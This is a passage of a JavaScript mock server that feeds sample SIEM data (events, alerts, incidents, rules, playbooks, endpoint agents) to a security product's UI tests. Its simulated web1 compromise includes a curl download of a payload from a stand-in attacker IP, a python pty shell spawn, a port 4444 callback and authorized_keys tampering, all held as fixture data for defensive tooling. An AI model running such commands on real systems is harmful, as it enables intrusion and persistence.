// Development and test server: serves ui/ and answers every route in docs/API.md
// with in-memory sample data. Run it with `node tests/ui/mock-server.mjs [port]`
// and sign in as admin, analyst or viewer with the password "mock".
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { sigmaRoutes } from './mock-sigma.mjs';
import { crownSources } from './mock-crown.mjs';
import { huntRoutes } from './mock-hunt.mjs';
import { geoRoute } from './mock-geo.mjs';
import { updatesRoutes } from './mock-updates.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.mjs': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8', '.json': 'application/json', '.svg': 'image/svg+xml' };

const iso = (ms) => new Date(ms).toISOString().replace(/\.\d+Z$/, 'Z');
const uuid = (n) => `0190a000-0000-7000-8000-${String(n).padStart(12, '0')}`;

export function sampleState(now = Date.now()) {
  const MIN = 60000, HOUR = 3600000, DAY = 86400000;
  const hosts = ['web1', 'gw', 'esxi1', 'ha', 'nas'];
  const ips = ['203.0.113.7', '198.51.100.23', '192.0.2.44', '10.0.10.20', '10.0.20.9'];
  const events = [];
  const specs = [
    ['syslog', 'sshd', 'web1', 'high', 'Failed password for root from 203.0.113.7 port 51022 ssh2', 'root', '203.0.113.7', 'login_failure'],
    ['syslog', 'sshd', 'web1', 'info', 'Accepted publickey for alice from 10.0.10.20 port 40122 ssh2', 'alice', '10.0.10.20', 'login_success'],
    ['syslog', 'nftables', 'gw', 'low', 'DROP IN=wan0 SRC=198.51.100.23 DST=10.0.10.1 PROTO=TCP DPT=23', null, '198.51.100.23', 'connection_blocked'],
    ['gelf', 'unifi', 'gw', 'medium', 'IDS: ET SCAN Potential SSH Scan from 192.0.2.44', null, '192.0.2.44', 'ids_alert'],
    ['syslog', 'esxi', 'esxi1', 'medium', 'Lockdown mode disabled for host esxi1', 'root', '10.0.20.9', 'config_change'],
    ['http', 'homeassistant', 'ha', 'medium', 'Login attempt failed from 198.51.100.23', 'admin', '198.51.100.23', 'login_failure'],
    ['graylog', 'sudo', 'nas', 'info', 'alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/zpool status', 'alice', '10.0.10.20', 'privilege_use'],
  ];
  for (let i = 0; i < 70; i++) {
    const s = specs[i % specs.length];
    const t = now - i * 17 * MIN - (i % 5) * 20000;
    events.push({
      id: uuid(1000 + i), time: iso(t), received: iso(t + 800), source: s[0], kind: s[1], host: s[2], severity: s[3], message: s[4],
      ...(s[5] ? { user: s[5] } : {}), src_ip: s[6], action: s[7],
      fields: s[1] === 'sshd' ? { 'process.pid': String(2000 + i), port: '22' } : {},
      tags: i % 9 === 0 ? ['ioc:abuse-ch'] : [],
    });
  }
  const T = (id, tactic) => ({ id, tactic });
  const ent = (kind, value) => ({ kind, value });
  const alerts = [
    { id: uuid(1), time: iso(now - 25 * MIN), rule_id: 'ssh-bruteforce', title: 'SSH brute force from one address', severity: 'high', risk: 40, techniques: [T('T1110', 'credential-access')], entities: [ent('ip', '203.0.113.7'), ent('host', 'web1'), ent('user', 'root')], event_ids: [uuid(1000), uuid(1007), uuid(1014)], summary: '23 failed SSH logins for root from 203.0.113.7 within 5 minutes.', incident_id: uuid(101), status: 'open' },
    { id: uuid(2), time: iso(now - 20 * MIN), rule_id: 'ssh-success-after-failures', title: 'Successful SSH login after repeated failures', severity: 'critical', risk: 80, techniques: [T('T1110.001', 'credential-access')], entities: [ent('ip', '203.0.113.7'), ent('user', 'root'), ent('host', 'web1')], event_ids: [uuid(1001)], summary: 'root logged in from 203.0.113.7 two minutes after 23 failures.', incident_id: uuid(101), status: 'open' },
    { id: uuid(3), time: iso(now - 3 * HOUR), rule_id: 'esxi-lockdown-off', title: 'ESXi lockdown mode disabled', severity: 'medium', risk: 30, techniques: [T('T1562', 'defense-evasion')], entities: [ent('host', 'esxi1'), ent('user', 'root')], event_ids: [uuid(1004)], summary: 'Lockdown mode was turned off on esxi1.', incident_id: uuid(102), status: 'open' },
    { id: uuid(4), time: iso(now - 5 * HOUR), rule_id: 'unifi-ids-scan', title: 'UniFi IDS: SSH scan', severity: 'low', risk: 10, techniques: [T('T1046', 'discovery')], entities: [ent('ip', '192.0.2.44'), ent('host', 'gw')], event_ids: [uuid(1003)], summary: 'The gateway IDS saw 192.0.2.44 scanning port 22.', incident_id: uuid(103), status: 'open' },
    { id: uuid(5), time: iso(now - 9 * HOUR), rule_id: 'ha-login-failure', title: 'Home Assistant login failures', severity: 'medium', risk: 25, techniques: [T('T1110', 'credential-access')], entities: [ent('ip', '198.51.100.23'), ent('host', 'ha')], event_ids: [uuid(1005)], summary: '6 failed Home Assistant logins from 198.51.100.23.', incident_id: uuid(103), status: 'closed' },
    { id: uuid(6), time: iso(now - 14 * HOUR), rule_id: 'risk-threshold', title: 'Risk threshold crossed for user:root', severity: 'high', risk: 0, techniques: [], entities: [ent('user', 'root')], event_ids: [], summary: 'user:root reached 120 risk points from 3 findings.', incident_id: uuid(101), status: 'open' },
  ];
  const mkInc = (n, id, title, status, severity, assignee, openedAgo, dueIn, alertIds, extra = {}) => ({
    id, number: n, title, status, severity, ...(assignee ? { assignee } : {}), opened: iso(now - openedAgo), updated: iso(now - openedAgo / 2), due: iso(now + dueIn),
    ...(status.startsWith('closed') ? { closed: iso(now - openedAgo / 3) } : {}), alert_ids: alertIds,
    entities: [...new Map(alertIds.flatMap((a) => alerts.find((x) => x.id === a).entities).map((e) => [e.kind + e.value, e])).values()],
    techniques: [], tags: [], ...extra,
  });
  const incidents = [
    mkInc(41, uuid(101), 'SSH compromise of web1 from 203.0.113.7', 'active', 'critical', 'alice', 40 * MIN, -15 * MIN, [uuid(1), uuid(2), uuid(6)]),
    mkInc(40, uuid(102), 'ESXi lockdown mode disabled', 'triage', 'medium', null, 3 * HOUR, 20 * HOUR, [uuid(3)]),
    mkInc(39, uuid(103), 'Scans and logins against the gateway and Home Assistant', 'new', 'medium', null, 9 * HOUR, 15 * HOUR, [uuid(4), uuid(5)]),
    mkInc(37, uuid(104), 'Password spray against Home Assistant', 'closed_false_positive', 'low', 'alice', 2 * DAY, 1 * DAY, [uuid(5)]),
  ];
  const timelines = {
    [uuid(101)]: [
      { id: 't1', time: iso(now - 40 * MIN), author: 'system', kind: 'alert', text: 'Alert added: SSH brute force from one address', data: null },
      { id: 't2', time: iso(now - 38 * MIN), author: 'system', kind: 'assign', text: 'Assigned to alice', data: null },
      { id: 't3', time: iso(now - 35 * MIN), author: 'alice', kind: 'note', text: 'Source is a known scanner on the abuse.ch list. Checking whether the login at 14:02 was real.', data: null },
      { id: 't4', time: iso(now - 30 * MIN), author: 'alice', kind: 'attachment', text: 'Attached query result: failed logins by source', data: { columns: ['src_ip', 'count'], rows: [{ src_ip: '203.0.113.7', count: 23 }, { src_ip: '198.51.100.23', count: 2 }] } },
      { id: 't5', time: iso(now - 28 * MIN), author: 'system', kind: 'status', text: 'Status changed from new to active', data: null },
      { id: 't6', time: iso(now - 20 * MIN), author: 'system', kind: 'playbook', text: 'Playbook ioc-enrichment ran (dry run)', data: { steps: [{ name: 'Look up IP', status: 'done' }, { name: 'Tag incident', status: 'done' }] } },
    ],
  };
  const graphFor = (inc) => {
    const al = inc.alert_ids.map((a) => alerts.find((x) => x.id === a));
    const nodes = [...al.map((a) => ({ id: a.id, type: 'alert', label: a.title, severity: a.severity })), ...inc.entities.map((e) => ({ id: `${e.kind}:${e.value}`, type: 'entity', label: `${e.kind}:${e.value}` }))];
    const edges = al.flatMap((a) => a.entities.map((e) => ({ from: a.id, to: `${e.kind}:${e.value}` })));
    return { nodes, edges };
  };
  const rule = (id, title, kind, severity, risk, techniques, enabled, source, hits) => ({ id, title, kind, severity, risk, techniques, enabled, source, hits_24h: hits });
  const rules = [
    rule('ssh-bruteforce', 'SSH brute force from one address', 'stream', 'high', 40, ['T1110'], true, 'shipped', 3),
    rule('ssh-success-after-failures', 'Successful SSH login after repeated failures', 'stream', 'critical', 80, ['T1110.001'], true, 'shipped', 1),
    rule('sudo-new-user', 'sudo to root by a new user', 'stream', 'medium', 20, ['T1548'], true, 'shipped', 0),
    rule('new-admin-account', 'New administrator account', 'stream', 'high', 50, ['T1136'], true, 'shipped', 0),
    rule('audit-log-cleared', 'Audit log cleared', 'stream', 'high', 50, ['T1070'], true, 'shipped', 0),
    rule('esxi-lockdown-off', 'ESXi lockdown mode disabled', 'stream', 'medium', 30, ['T1562'], true, 'shipped', 1),
    rule('unifi-ids-scan', 'UniFi IDS: SSH scan', 'stream', 'low', 10, ['T1046'], true, 'shipped', 4),
    rule('port-scan', 'Port scan from one address', 'scheduled', 'medium', 25, ['T1046'], true, 'shipped', 2),
    rule('ha-login-failure', 'Home Assistant login failures', 'stream', 'medium', 25, ['T1110'], false, 'shipped', 0),
    rule('custom-rare-process', 'Rare process on nas', 'scheduled', 'low', 10, ['T1059'], true, 'custom', 0),
  ];
  const yamlFor = (r) => `id: ${r.id}\ntitle: ${r.title}\nseverity: ${r.severity}\nrisk: ${r.risk}\ntechniques: [${r.techniques.join(', ')}]\ndescription: Why ${r.title.toLowerCase()} matters.\ndetection:\n  selection:\n    action: login_failure\n  condition: selection\nthreshold:\n  count: 5\n  within: 5m\n  by: [src_ip]\n`;
  const TACTICS = [
    ['initial-access', 'Initial Access', [['T1190', 'Exploit Public-Facing App'], ['T1078', 'Valid Accounts']]],
    ['execution', 'Execution', [['T1059', 'Command and Scripting'], ['T1204', 'User Execution']]],
    ['persistence', 'Persistence', [['T1136', 'Create Account'], ['T1098', 'Account Manipulation'], ['T1053', 'Scheduled Task']]],
    ['privilege-escalation', 'Privilege Escalation', [['T1548', 'Abuse Elevation Control']]],
    ['defense-evasion', 'Defense Evasion', [['T1070', 'Indicator Removal'], ['T1562', 'Impair Defenses']]],
    ['credential-access', 'Credential Access', [['T1110', 'Brute Force'], ['T1110.001', 'Password Guessing'], ['T1552', 'Unsecured Credentials']]],
    ['discovery', 'Discovery', [['T1046', 'Network Service Discovery'], ['T1087', 'Account Discovery']]],
    ['lateral-movement', 'Lateral Movement', [['T1021', 'Remote Services']]],
    ['command-and-control', 'Command and Control', [['T1071', 'Application Layer Protocol']]],
    ['exfiltration', 'Exfiltration', [['T1041', 'Exfiltration Over C2']]],
  ];
  const attack = { tactics: TACTICS.map(([id, name, techs]) => ({ id, name, techniques: techs.map(([tid, tname]) => ({ id: tid, name: tname, rules: rules.filter((r) => r.techniques.includes(tid)).length })) })) };
  const graphNodes = (steps) => ({
    nodes: [{ id: 'trigger', kind: 'trigger', name: 'Alert opened', x: 40, y: 30, params: { on: 'alert' } }, ...steps.map(([id, kind, name], i) => ({ id, kind, name, x: 40 + (i % 2) * 200, y: 120 + i * 80, params: {} }))],
    edges: [],
  });
  const mkGraph = (steps) => { const g = graphNodes(steps); let prev = 'trigger'; for (const s of steps) { g.edges.push({ from: prev, to: s[0] }); prev = s[0]; } return g; };
  const playbooks = [
    { id: 'brute-force-triage', name: 'Brute force triage', trigger: 'alert: ssh-bruteforce', enabled: true, runs_24h: 3, yaml: 'trigger: alert\nsteps: []\n', graph: mkGraph([['q1', 'query', 'Failed logins by source'], ['e1', 'enrich', 'Look up the source'], ['c1', 'condition', 'Known bad?'], ['ap', 'approve', 'Approve the block'], ['a1', 'action', 'Block on the gateway']]) },
    { id: 'ioc-enrichment', name: 'IOC hit enrichment', trigger: 'alert: ioc-match', enabled: true, runs_24h: 1, yaml: 'trigger: alert\nsteps: []\n', graph: mkGraph([['e1', 'enrich', 'Enrich entities'], ['n1', 'note', 'Add a note']]) },
    { id: 'new-admin-review', name: 'New admin account review', trigger: 'alert: new-admin-account', enabled: false, runs_24h: 0, yaml: 'trigger: alert\nsteps: []\n', graph: mkGraph([['q1', 'query', 'Who created it'], ['ap', 'approve', 'Approve disabling the account']]) },
  ];
  const runs = [
    { id: uuid(901), playbook: 'brute-force-triage', incident: uuid(101), status: 'waiting_approval', prompt: 'Block 203.0.113.7 on gw?', steps: [{ name: 'Failed logins by source', status: 'done', output: '1 row' }, { name: 'Look up the source', status: 'done', output: 'listed on abuse.ch' }, { name: 'Known bad?', status: 'done', output: 'true' }, { name: 'Approve the block', status: 'waiting', output: 'block 203.0.113.7 on gw' }, { name: 'Block on the gateway', status: 'pending', output: '' }] },
    { id: uuid(902), playbook: 'ioc-enrichment', incident: uuid(103), status: 'done', steps: [{ name: 'Enrich entities', status: 'done', output: '2 matches' }, { name: 'Add a note', status: 'done', output: '' }] },
    { id: uuid(903), playbook: 'brute-force-triage', incident: uuid(102), status: 'failed', steps: [{ name: 'Failed logins by source', status: 'failed', output: 'query timed out' }] },
  ];
  const iocs = [
    { id: 'ioc1', type: 'ip', value: '203.0.113.7', source: 'abuse.ch', confidence: 90, severity: 'high', tags: ['scanner', 'ssh'], description: 'SSH brute force source', first_seen: iso(now - 20 * DAY), last_seen: iso(now - 2 * HOUR), expires: null, hits: 24 },
    { id: 'ioc2', type: 'cidr', value: '198.51.100.0/24', source: 'manual', confidence: 60, severity: 'medium', tags: ['probe'], description: '', first_seen: iso(now - 9 * DAY), last_seen: iso(now - 9 * HOUR), expires: iso(now + 20 * DAY), hits: 8 },
    { id: 'ioc3', type: 'domain', value: 'evil.example', source: 'otx', confidence: 75, severity: 'high', tags: ['c2'], description: 'C2 domain', first_seen: iso(now - 3 * DAY), last_seen: iso(now - 3 * DAY), expires: null, hits: 0 },
    { id: 'ioc4', type: 'hash', value: 'd41d8cd98f00b204e9800998ecf8427e', source: 'misp', confidence: 50, severity: 'low', tags: [], description: '', first_seen: iso(now - 12 * DAY), last_seen: iso(now - 12 * DAY), expires: null, hits: 0 },
    { id: 'ioc5', type: 'url', value: 'http://bad.example/payload.sh', source: 'abuse.ch', confidence: 85, severity: 'high', tags: ['malware'], description: 'Dropper URL', first_seen: iso(now - 1 * DAY), last_seen: iso(now - 1 * DAY), expires: null, hits: 1 },
  ];
  // Endpoint fleet: three agents (one isolated, one offline with a collector error), commands in
  // every state, an inventory, and one storyline around the web1 alerts.
  const agentId = (n) => `0190b000-0000-7000-8000-${String(n).padStart(12, '0')}`;
  const mkAgent = (n, hostname, extra = {}) => ({
    id: agentId(n), hostname, machine_id: `mid-${hostname}`, os: 'Debian 13', kernel: '6.12.7', version: '0.4.2', first_seen: iso(now - 20 * DAY), last_seen: iso(now - 12000),
    address: `10.0.10.${30 + n}`, online: true, isolated: false, isolated_until: null, policy_version: '9f3a77c1d2e4b605', uptime_s: 3 * DAY / 1000 + n * 977, revoked: false,
    stats: { cpu_percent: 1.4, rss_bytes: 41943040, events_sent: 182340, buffered: 0, dropped: 0, collectors: { process: 90210, network: 61480, file: 30100, auth: 550 }, errors: {} }, ...extra,
  });
  const agents = [
    mkAgent(1, 'web1'),
    mkAgent(2, 'nas', { isolated: true, isolated_until: iso(now + 42 * MIN), last_seen: iso(now - 20000) }),
    mkAgent(3, 'build01', { online: false, last_seen: iso(now - 7 * HOUR), os: 'Ubuntu 24.04', kernel: '6.8.0', version: '0.4.1', policy_version: '41b8e0aa7c19d3f2', stats: { cpu_percent: 0, rss_bytes: 38797312, events_sent: 90012, buffered: 4210, dropped: 12, collectors: { process: 50000, network: 31000, file: 9012 }, errors: { auditd: 'permission denied opening the audit socket' } } }),
    // A Windows workstation: event log channels instead of Linux collectors.
    mkAgent(4, 'WS-FIN-07', { os: 'Windows 11 Pro 23H2', kernel: '10.0.22631.4602', version: '0.4.2', stats: { cpu_percent: 0.8, rss_bytes: 30408704, events_sent: 51230, buffered: 0, dropped: 0, collectors: { 'winlog:Security': 30120, 'winlog:Microsoft-Windows-Sysmon/Operational': 18400, 'winlog:Microsoft-Windows-PowerShell/Operational': 2210, 'winlog:System': 500 }, errors: { 'winlog:Microsoft-Windows-AppLocker/EXE and DLL': 'the channel is not enabled on this host' } } }),
  ];
  const cmd = (n, agent, action, args, state, extra = {}) => ({
    id: uuid(7000 + n), agent_id: agent.id, action, args, state, author: 'alice', incident_id: null, created: iso(now - n * 9 * MIN), sent: state === 'queued' ? null : iso(now - n * 9 * MIN + 20000),
    finished: ['done', 'failed', 'expired'].includes(state) ? iso(now - n * 9 * MIN + 60000) : null, output: null, file: null, ...extra,
  });
  const commands = [
    cmd(1, agents[0], 'triage', {}, 'queued', { incident_id: uuid(101) }),
    cmd(2, agents[0], 'collect_file', { path: '/tmp/payload.sh' }, 'sent', { incident_id: uuid(101) }),
    cmd(3, agents[0], 'collect_file', { path: '/etc/cron.d/x' }, 'done', { output: { size: 214, sha256: 'a'.repeat(64) }, file: { sha256: 'a'.repeat(64), size: 214 } }),
    cmd(4, agents[0], 'live', { command: 'ps', arg: 'aux' }, 'done', { output: 'USER  PID  COMMAND\nroot  1  /sbin/init\nwww   4102  /tmp/payload\n' }),
    cmd(5, agents[0], 'kill', { pid: 4102, entity_id: 'p-payload' }, 'failed', { output: { error: 'the pid is no longer that process' } }),
    cmd(6, agents[0], 'yara_scan', { paths: ['/tmp', '/var/www'] }, 'expired'),
    cmd(7, agents[1], 'isolate', { minutes: 60 }, 'done', { author: 'admin', output: { isolated: true } }),
    cmd(8, agents[0], 'inventory', {}, 'done', { output: { packages: 41 } }),
  ];
  const packages = ['openssh-server', 'openssl', 'libc6', 'bash', 'coreutils', 'curl', 'nginx', 'python3', 'systemd', 'sudo', 'util-linux', 'zlib1g', 'tar', 'gzip', 'grep', 'sed', 'apt', 'dpkg', 'perl', 'rsyslog']
    .flatMap((name, i) => [{ name, version: `${1 + (i % 4)}.${i}.${(i * 7) % 10}-1` }, ...(i % 2 ? [{ name: `${name}-dev`, version: `${1 + (i % 4)}.${i}.${(i * 7) % 10}-1` }] : [])]);
  const inventories = { [agents[0].id]: { collected: iso(now - 2 * HOUR), packages } };
  // The programs the server's package brings (docs/API.md "Agent installers").
  const installers = [
    { name: 'airgap-agent-linux-aarch64', platform: 'linux', size: 30121984, sha256: '1a'.repeat(32), modified: iso(now - 3 * DAY) },
    { name: 'airgap-agent-linux-x86_64', platform: 'linux', size: 32505856, sha256: '2b'.repeat(32), modified: iso(now - 3 * DAY) },
    { name: 'airgap-agent.exe', platform: 'windows', size: 21495808, sha256: '3f'.repeat(32), modified: iso(now - 3 * DAY) },
    { name: 'airgap-sensor-linux-aarch64', platform: 'linux', size: 9437184, sha256: '4d'.repeat(32), modified: iso(now - 3 * DAY) },
    { name: 'airgap-sensor-linux-x86_64', platform: 'linux', size: 10485760, sha256: '5e'.repeat(32), modified: iso(now - 3 * DAY) },
    { name: 'ca.pem', platform: 'any', size: 1188, sha256: 'c4'.repeat(32), modified: iso(now - 30 * DAY) },
  ];
  const tokens = [
    { id: 'tk1', label: 'web servers, December', created_by: 'admin', created: iso(now - 2 * DAY), expires: iso(now + 5 * DAY), max_uses: 5, uses: 1, revoked: false, usable: true },
    { id: 'tk2', label: 'build hosts', created_by: 'admin', created: iso(now - 20 * DAY), expires: iso(now - 6 * DAY), max_uses: 3, uses: 3, revoked: false, usable: false },
    { id: 'tk3', label: 'trial laptop', created_by: 'alice', created: iso(now - 9 * DAY), expires: iso(now + 12 * DAY), max_uses: 1, uses: 0, revoked: true, usable: false },
  ];
  const defaultPolicy = { scope: 'default', policy: { telemetry: { process: true, network: true, file: true, auth: true }, live: { allowed: ['ps', 'netstat', 'ls', 'who', 'df'] }, collect_max_bytes: 52428800 }, is_override: false, updated: iso(now - 9 * DAY), author: 'admin', version: '9f3a77c1d2e4b605' };
  const proc = (key, name, pid, ppid, parent, cmdline, extra = {}) => ({ entity_id: `p-${key}`, agent_id: agents[0].id, host: 'web1', pid, ppid, parent_entity_id: parent ? `p-${parent}` : null, name, executable: `/usr/bin/${name}`, command_line: cmdline, user: 'root', sha256: key.padEnd(64, '0'), start: iso(now - 24 * MIN + pid), end: null, exit_code: null, ...extra });
  const tree = {
    root: 'p-bash',
    processes: [
      proc('bash', 'bash', 4021, 811, null, '-bash'),
      proc('curl', 'curl', 4088, 4021, 'bash', 'curl -o /tmp/payload.sh http://203.0.113.7/payload.sh', { end: iso(now - 23 * MIN), exit_code: 0 }),
      proc('payload', 'payload', 4102, 4021, 'bash', '/tmp/payload --daemon', { executable: '/tmp/payload' }),
      proc('python', 'python3', 4130, 4102, 'payload', 'python3 -c "import pty;pty.spawn(\'/bin/sh\')"'),
    ],
    links: [
      { entity_id: 'p-curl', kind: 'network', key: '1:Zk8Qm0a2Yc1', detail: { action: 'connect', src_ip: '10.0.10.31', dst_ip: '203.0.113.7', 'source.port': '51814', 'destination.port': '80', transport: 'tcp', direction: 'outbound' }, time: iso(now - 23 * MIN), count: 1 },
      { entity_id: 'p-curl', kind: 'file', key: '/tmp/payload.sh', detail: { action: 'create', sha256: 'b'.repeat(64), target_path: null }, time: iso(now - 23 * MIN), count: 2 },
      { entity_id: 'p-payload', kind: 'network', key: '1:Qp2Vv9n7Lr5', detail: { action: 'connect', src_ip: '10.0.10.31', dst_ip: '203.0.113.7', 'source.port': '51990', 'destination.port': '4444', transport: 'tcp', direction: 'outbound' }, time: iso(now - 20 * MIN), count: 14 },
      { entity_id: 'p-payload', kind: 'file', key: '/etc/cron.d/x', detail: { action: 'write', sha256: 'a'.repeat(64), target_path: null }, time: iso(now - 19 * MIN), count: 1 },
      { entity_id: 'p-python', kind: 'file', key: '/root/.ssh/authorized_keys', detail: { action: 'write', sha256: null, target_path: null }, time: iso(now - 18 * MIN), count: 1 },
    ],
  };
  const treeGraph = (entityId) => {
    const nodes = [], edges = [];
    for (const p of tree.processes) {
      nodes.push({ id: p.entity_id, type: 'process', label: `${p.name} (${p.pid})`, root: p.entity_id === tree.root, target: p.entity_id === entityId, ended: !!p.end });
      if (p.parent_entity_id) edges.push({ from: p.parent_entity_id, to: p.entity_id });
    }
    const seen = new Set();
    for (const l of tree.links) {
      const id = l.kind === 'network' ? `net:${l.key}` : `file:${l.key}`;
      if (!seen.has(id)) { seen.add(id); nodes.push({ id, type: l.kind, label: l.kind === 'network' ? `${l.detail.dst_ip}:${l.detail['destination.port']}` : l.key.split('/').pop(), key: l.key }); }
      edges.push({ from: l.entity_id, to: id, label: l.detail.action });
    }
    return { nodes, edges };
  };
  const storylineFor = (alertIds) => {
    const hit = alertIds.filter((id) => id === uuid(1) || id === uuid(2));
    const g = treeGraph(null);
    if (!hit.length) return { graph: { nodes: [], edges: [] }, processes: [], links: [], roots: [], community_ids: [], hosts: [], truncated: false };
    for (const id of hit) {
      const a = alerts.find((x) => x.id === id);
      g.nodes.push({ id, type: 'alert', label: a.title, severity: a.severity });
      g.edges.push({ from: id, to: id === uuid(1) ? 'p-bash' : 'p-payload' });
    }
    return { graph: g, processes: tree.processes, links: tree.links, roots: [tree.root], community_ids: tree.links.filter((l) => l.kind === 'network').map((l) => l.key), hosts: ['web1'], truncated: false };
  };
  const intel = intelState(now, iocs, events, rules, attack);
  const perMinute = Array.from({ length: 60 }, (_, i) => ({ t: iso(now - (59 - i) * MIN), count: 180 + Math.round(60 * Math.sin(i / 6)) + (i % 7) * 4 }));
  const partitions = Array.from({ length: 30 }, (_, i) => ({ day: new Date(now - (29 - i) * DAY).toISOString().slice(0, 10), events: 40000 + ((i * 7919) % 9000), bytes: 90e6 + ((i * 104729) % 30e6) }));
  return {
    notify: notifySample(now),
    now, events, alerts, incidents, timelines, graphFor, agents, commands, inventories, installers, tokens, defaultPolicy, tree, treeGraph, storylineFor, rules, yamlFor, attack, playbooks, runs, iocs, intel, perMinute, partitions,
    feeds: [{ name: 'abuse-ch', path: 'intel/inbox/abuse-ch', last_import: iso(now - 3 * HOUR), count: 412 }, { name: 'otx', path: 'intel/inbox/otx', last_import: null, count: 0 }],
    saved: [{ id: 's1', name: 'Failed SSH logins by source', query: 'action=login_failure | stats count by src_ip | sort -count', range: '-24h' }],
    dashboards: [
      { id: 'ssh', name: 'SSH activity', panels: [
        { id: 'p1', title: 'Failed logins over time', query: 'action=login_failure | timechart span=1h count', range: '-24h', viz: 'line', w: 8, h: 3 },
        { id: 'p2', title: 'Failures', query: 'action=login_failure | stats count', range: '-24h', viz: 'stat', w: 4, h: 3 },
        { id: 'p3', title: 'Top sources', query: 'action=login_failure | stats count by src_ip | sort -count', range: '-24h', viz: 'bar', w: 6, h: 3 },
        { id: 'p4', title: 'Events by kind', query: '* | stats count by kind', range: '-24h', viz: 'pie', w: 6, h: 3 },
      ] },
      { id: 'estate', name: 'Estate', panels: [{ id: 'p5', title: 'Latest events', query: '* | head 10', range: '-1h', viz: 'table', w: 12, h: 3 }] },
    ],
    users: [{ username: 'admin', role: 'admin', created: iso(now - 90 * DAY) }, { username: 'analyst', role: 'analyst', created: iso(now - 60 * DAY) }, { username: 'viewer', role: 'viewer', created: iso(now - 30 * DAY) }],
    connectors: [{ name: 'unifi', kind: 'unifi', url: 'https://10.0.10.1', enabled: true, secret_set: true }, { name: 'home-assistant', kind: 'home-assistant', url: 'https://ha.example:8123', enabled: true, secret_set: true }],
    audit: [
      { time: iso(now - 30 * MIN), user: 'alice', action: 'incident.note', target: 'INC-0041', detail: 'added a note' },
      { time: iso(now - 2 * HOUR), user: 'admin', action: 'rule.update', target: 'ssh-bruteforce', detail: 'threshold 5 to 8' },
      { time: iso(now - 1 * DAY), user: 'admin', action: 'user.create', target: 'viewer', detail: 'role viewer' },
    ],
    nextId: 5000,
  };
}

// A small query engine over the sample events: enough for realistic shapes, not the real language.
function parseQuery(q) {
  const quotes = [...q.matchAll(/"/g)];
  if (quotes.length % 2) return { error: 'unterminated quoted string', at: Buffer.byteLength(q.slice(0, quotes[quotes.length - 1].index)) };
  const stages = [];
  let off = 0;
  for (const part of q.split('|')) { stages.push({ text: part, off }); off += part.length + 1; }
  const cmds = new Set(['where', 'stats', 'timechart', 'sort', 'head', 'tail', 'table', 'fields', 'rename', 'eval', 'dedup', 'top', 'rare', 'lookup']);
  for (let i = 1; i < stages.length; i++) {
    const t = stages[i].text;
    const lead = t.length - t.trimStart().length;
    const word = t.trim().split(/\s+/)[0];
    if (!word) return { error: 'expected a command after the pipe', at: Buffer.byteLength(q.slice(0, stages[i].off + lead)) };
    if (!cmds.has(word)) return { error: `unknown command: ${word}`, at: Buffer.byteLength(q.slice(0, stages[i].off + lead)) };
  }
  return { stages: stages.map((s) => s.text.trim()) };
}

function matches(e, clause) {
  const terms = clause.match(/(?:[^\s"]+|"[^"]*")+/g) || [];
  return terms.every((t) => {
    if (t === '*' || t === 'AND') return true;
    const m = /^([\w.]+)(!=|=)(.+)$/.exec(t);
    if (m) {
      const val = m[3].replace(/^"|"$/g, '');
      const got = e[m[1]] ?? e.fields?.[m[1]] ?? (m[1] === 'tags' ? e.tags.join(',') : undefined);
      const re = new RegExp('^' + val.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$', 'i');
      const hit = got !== undefined && re.test(String(got));
      return m[2] === '=' ? hit : !hit;
    }
    return e.message.toLowerCase().includes(t.replace(/^"|"$/g, '').toLowerCase());
  });
}

function runQuery(st, q, limit = 500) {
  const p = parseQuery(q);
  if (p.error) return { error: p };
  const head = p.stages[0].replace(/\b(earliest|latest)=\S+/g, '').trim();
  let evs = st.events.filter((e) => head === '' || head.split(/\s+OR\s+/).some((c) => matches(e, c)));
  const matched = evs.length;
  const get = (e, f) => e[f] ?? e.fields?.[f] ?? '';
  let columns = ['_id', '_time', 'host', 'kind', 'user', 'src_ip', 'message'];
  let rows = evs.map((e) => ({ _id: e.id, _time: e.time, host: e.host, kind: e.kind, user: e.user ?? '', src_ip: e.src_ip ?? '', message: e.message }));
  let span;
  for (const cmd of p.stages.slice(1)) {
    const [name, ...restw] = cmd.split(/\s+/);
    const rest = restw.join(' ');
    if (name === 'stats') {
      const [aggs, by] = rest.split(/\s+by\s+/);
      const byf = by ? by.split(/\s*,\s*/) : [];
      const groups = new Map();
      for (const e of evs) { const k = byf.map((f) => get(e, f)).join('\u0001'); (groups.get(k) || groups.set(k, []).get(k)).push(e); }
      const specs = aggs.split(/\s*,\s*/).map((a) => { const m = /^(\w+)(?:\((\w+)\))?(?:\s+as\s+(\w+))?$/.exec(a.trim()); return m ? { fn: m[1], f: m[2], as: m[3] || (m[2] ? `${m[1]}(${m[2]})` : m[1]) } : { fn: 'count', as: 'count' }; });
      rows = [...groups.entries()].map(([k, g]) => {
        const r = {};
        byf.forEach((f, i) => { r[f] = k.split('\u0001')[i]; });
        for (const s of specs) r[s.as] = s.fn === 'dc' ? new Set(g.map((e) => get(e, s.f))).size : g.length;
        return r;
      });
      columns = [...byf, ...specs.map((s) => s.as)];
    } else if (name === 'timechart') {
      const bucket = 3600000;
      const by = /\bby\s+(\w+)/.exec(rest);
      const t0 = Math.floor((st.now - 24 * bucket) / bucket) * bucket;
      const names = by ? [...new Set(evs.map((e) => get(e, by[1]) || 'none'))] : ['count'];
      rows = Array.from({ length: 25 }, (_, i) => {
        const r = { _time: iso(t0 + i * bucket) };
        for (const n of names) r[n] = evs.filter((e) => { const t = new Date(e.time).getTime(); return t >= t0 + i * bucket && t < t0 + (i + 1) * bucket && (!by || (get(e, by[1]) || 'none') === n); }).length;
        return r;
      });
      columns = ['_time', ...names];
      span = bucket / 1000;
    } else if (name === 'sort') {
      const f = rest.split(/\s*,\s*/)[0];
      const desc = f.startsWith('-');
      const k = f.replace(/^[-+]/, '');
      rows = [...rows].sort((a, b) => (desc ? -1 : 1) * (typeof a[k] === 'number' ? a[k] - b[k] : String(a[k]).localeCompare(String(b[k]))));
    } else if (name === 'head') rows = rows.slice(0, Number(rest) || 10);
    else if (name === 'tail') rows = rows.slice(-(Number(rest) || 10));
  }
  const truncated = rows.length > limit;
